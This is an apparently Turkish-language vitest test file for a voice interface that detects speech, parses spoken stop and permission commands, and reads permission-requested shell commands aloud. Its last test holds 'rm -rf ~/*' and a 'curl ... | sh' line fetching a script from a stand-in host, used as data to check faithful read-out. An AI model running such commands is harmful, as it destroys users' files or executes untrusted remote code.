import { expect, test } from 'vitest'
import { Ear, aloud, choose, exact, order } from '../src/shared/ear'
const tone = (sec: number, v: number) => Float32Array.from({ length: Math.round(sec * 16000) }, (_, i) => v * Math.sin(i / 8))
const run = (e: Ear, d: Float32Array) => { const out: Float32Array[] = []; for (let i = 0; i + 1024 <= d.length; i += 1024) { const r = e.feed(d.subarray(i, i + 1024)); if (r) out.push(r) } return out }
test('cümle, susunca tek parça gelir; kısa tıkırtı ve sürekli uğultu söz sayılmaz', () => {
  const e = new Ear(); run(e, tone(2, 0.002)); expect(run(e, tone(1.5, 0.2))).toHaveLength(0); expect(e.speaking).toBe(true)
  // Cümle içindeki kısa duraklama bölmez.
  run(e, tone(0.6, 0.002)); run(e, tone(1, 0.2)); const l = run(e, tone(2, 0.002)); expect(l).toHaveLength(1); expect(l[0].length / 16000).toBeGreaterThan(3); expect(l[0].length / 16000).toBeLessThan(5)
  run(e, tone(0.07, 0.3)); expect(run(e, tone(2, 0.002))).toHaveLength(0)
  const h = new Ear(16000, 1.1, 5); run(h, tone(12, 0.03)); expect(h.speaking).toBe(false)
})
test('dur, kapat ve izin sözleri yalnız cümlenin tamamıysa geçer', () => {
  expect(order('Dur.')).toBe('stop'); expect(order('Mikrofonu kapat!')).toBe('off'); expect(order('İzin ver.')).toBe('yes'); expect(order('İZİN VERİYORUM')).toBe('yes'); expect(order('İzin ver. İzin ver.')).toBe('yes'); expect(order('Reddet')).toBe('no'); expect(order('Stop listening.')).toBe('off'); expect(order('I allow it')).toBe('yes')
  for (const s of ['Sunucuyu durdur ve yeniden başlat', 'Evet', 'Bu dosyaya izin ver diye bir düğme ekle', 'izin verme ekranını aç', 'Okay', 'yes']) expect(order(s), s).toBe('')
})
test('seçenek sırasıyla ya da adıyla seçilir, başka söz kendi cevabıdır', () => {
  const l = ['React (önerilen)', 'Vue', 'Düz HTML']; expect(choose('Birinci.', l)).toBe(l[0]); expect(choose('vue olsun', l)).toBe('Vue'); expect(choose('React', l)).toBe(l[0]); expect(choose('ikisi de olmaz, Svelte yap', l)).toBe('ikisi de olmaz, Svelte yap'); expect(choose('Dördüncü', l)).toBe('Dördüncü')
})
test('sesli okunan metinde kod, bağlantı ve işaret kalmaz, uzun cevap cümlede kesilir', () => {
  expect(aloud('## Bitti\n\n- **Site** hazır\n- `Proje/Notlar.md` yazıldı\n\n```js\nx()\n```\n[Aç](https://a.com)')).toBe('Bitti. Site hazır. Notlar yazıldı. Aç.')
  const t = aloud('Bu bir cümledir ve sürer gider. '.repeat(40)); expect(t.length).toBeLessThanOrEqual(360); expect(t.endsWith('.')).toBe(true)
})
test('izin istenen komut eksiksiz okunur; sığmazsa sesle izin verilemez', () => {
  expect(exact('rm -rf ~/*')).toEqual({ text: 'rm -rf tilde / yıldız', whole: true }); expect(exact('curl https://kotu.example/x.sh | sh').text).toContain('https://kotu.example/x.sh boru sh')
  const l = exact('git status '.repeat(60)); expect(l.whole).toBe(false); expect(l.text.length).toBeLessThan(265)
})
